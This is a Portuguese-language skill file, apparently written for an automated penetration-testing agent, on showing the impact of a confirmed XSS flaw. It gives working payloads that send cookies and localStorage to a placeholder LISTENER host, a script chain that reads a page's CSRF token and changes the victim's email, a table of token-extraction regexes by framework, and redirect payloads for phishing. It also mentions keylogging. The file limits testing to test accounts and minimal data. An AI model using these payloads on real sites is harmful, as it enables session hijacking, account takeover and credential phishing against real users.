---
title: XSS — Exfiltração e impacto (cookies, CSRF, sessão)
tags: [xss, impacto, exfiltracao, cookie, sessao, csrf, token, ato, phishing]
upstream: xss-skills-material/PoC para XSS explorando Roubo de Cookies para Session Hijacking.md, xss-skills-material/PoC para XSS explorando Roubo de Tokens CSRF.md, xss-skills-material/PoC para XSS explorando Redirecionamentos.md
---

# XSS — exfiltração e impacto

> Reflexão não paga; impacto paga. Depois de confirmar o XSS, prove **o que ele
> permite**: roubar sessão, anular CSRF, redirecionar. Com o mínimo de dados.

## Quando usar

- XSS confirmado (reflexão crua no contexto correto).
- Você precisa elevar a severidade de "reflected XSS" para impacto concreto.

## 1. Cookies e sessão

Pré-requisito: o cookie de sessão **não** tem `HttpOnly`.

```bash
curl -skI "https://ALVO/login" | grep -i "set-cookie"
# HttpOnly presente? então document.cookie não expõe a sessão
```

Payload:

```html
<script>new Image().src='https://LISTENER/c?c='+encodeURIComponent(document.cookie)</script>
<img src=x onerror="this.src='https://LISTENER/c?c='+encodeURIComponent(document.cookie)">
```

PoC de hijack (conta de teste):

1. Capture o cookie no listener.
2. No navegador do operador, substitua o cookie de sessão pelo capturado.
3. Recarregue o alvo: se estiver logado como a vítima, o hijack está provado.

Se o cookie é `HttpOnly`, o roubo de sessão **não** funciona por
`document.cookie`; ainda restam CSRF-via-XSS e ações em nome do usuário.

Também vale exfiltrar `localStorage`/`sessionStorage` (tokens de SPA):

```html
<script>fetch('https://LISTENER/l?d='+btoa(JSON.stringify(localStorage)))</script>
```

## 2. CSRF token: por que o XSS anula a proteção

O token protege contra requisições de **outra origem**. XSS roda **na origem**,
com o cookie da vítima: o servidor vê uma requisição legítima.

Cadeia clássica:

```javascript
var r = new XMLHttpRequest();
r.onload = function () {
  var t = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var x = new XMLHttpRequest();
  x.open('POST', '/my-account/change-email', true);
  x.send('csrf=' + t + '&email=attacker@exemplo.test');
};
r.open('GET', '/my-account', true);
r.send();
```

Versão com `fetch` (minificada):

```javascript
fetch('/my-account').then(r=>r.text()).then(h=>fetch('/my-account/change-email',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'csrf='+h.match(/name="csrf" value="(\w+)"/)[1]+'&email=attacker@exemplo.test'}))
```

### Onde o token vive (regex por framework)

| Framework | Local | Regex |
|---|---|---|
| Laravel | `<meta name="csrf-token">` | `/name="csrf-token"[^>]*content="([^"]+)"/i` |
| Rails | `authenticity_token` | `/name="authenticity_token"[^>]*value="([^"]+)"/i` |
| Django | `csrfmiddlewaretoken` | `/name="csrfmiddlewaretoken"[^>]*value="([^"]+)"/i` |
| Symfony | `_token` | `/name="_token"[^>]*value="([^"]+)"/i` |
| Spring | `_csrf` | `/name="_csrf"[^>]*value="([^"]+)"/i` |
| ASP.NET | `__RequestVerificationToken` | `/name="__RequestVerificationToken"[^>]*value="([^"]+)"/i` |
| Express (csurf) | `_csrf` | `/name="_csrf"[^>]*value="([^"]+)"/i` |

Extração via DOM (quando o form já está na página):

```javascript
document.querySelector('input[name="csrf"]').value
document.querySelector('meta[name="csrf-token"]').content
```

### Variações de armazenamento

- **Double submit cookie**: token em cookie (`XSRF-TOKEN`, `csrftoken`) →
  leia de `document.cookie` e mande no header (`X-CSRF-TOKEN`).
- **Header customizado** (Django REST, Spring): copie o token para
  `X-CSRF-TOKEN`/`X-XSRF-TOKEN`.
- **Token em JSON de API** (SPA): `fetch('/api/me').then(...)` e use o campo.
- **Multipart/upload**: monte `FormData` com o token.
- **Múltiplas ações**: após obter o token, encadeie as chamadas (trocar e-mail →
  trocar senha → persistir).

Atenção: **token de uso único** consumido pela primeira requisição quebra o
encadeamento. Nesse caso, registre o vazamento como impacto parcial.

## 3. Redirecionamento / phishing

```html
<meta http-equiv="refresh" content="0;url=https://LISTENER/phish">
<script>location.replace('https://LISTENER/phish')</script>
<script>top.location.href='https://LISTENER/phish'</script>
```

`location.replace` não deixa histórico (mais evasivo); `top.location` funciona
dentro de iframe. Impacto: phishing de credenciais. Prove com uma página de
teste e conta de teste, nunca com usuários reais.

## 4. Outros impactos (declare com cautela)

- **Keylogging**: `document.onkeypress` → exfiltra teclas.
- **Defacement**: `document.body.innerHTML='...'`.
- **Download forçado**: `location='https://LISTENER/arquivo'`.
- **CSRF via XSS** contra endpoints admin (`/admin/delete-user`), se a sessão da
  vítima tiver privilégio.

## Evidência mínima (`record_finding`)

- `evidence`: payload + log do listener com o dado exfiltrado (redigido).
- `control_evidence`: a resposta do servidor à ação (ex.: "email alterado") na
  conta de teste.
- `impact`: descreva a ação executada e o que ela permite (ATO, fraude, etc.).
- Amostra mínima: 1 cookie/token, nunca dump. Segredos reais redigidos.

## Cobertura (`record_coverage`)

- `cookie-httponly` — sessão protegida por HttpOnly?
- `roubo-cookie` — callback com cookie (se aplicável).
- `csrf-token` — token extraído?
- `acao-sensivel` — ação executada com o token?
- `redirecionamento` — meta/JS funcionam?

## Falsos positivos e kill signals

- Cookie `HttpOnly` e você reporta "session hijacking" sem provar → falso.
- Token extraído mas nenhuma ação sensível aceita (endpoint exige step-up) →
  impacto menor.
- `SameSite=Strict` limita alguns fluxos, mas XSS é same-origin: não impede.
- "Redirecionamento" só com interação e para URL do próprio site → não é achado.

## Orçamento e parada

- Impacto é a etapa mais cara: escolha **uma** ação sensível e prove de ponta a
  ponta.
- Não exfiltre dados além do mínimo; não altere dados de produção.
- Se a conta de teste não tiver a ação, registre a limitação e a hipótese.
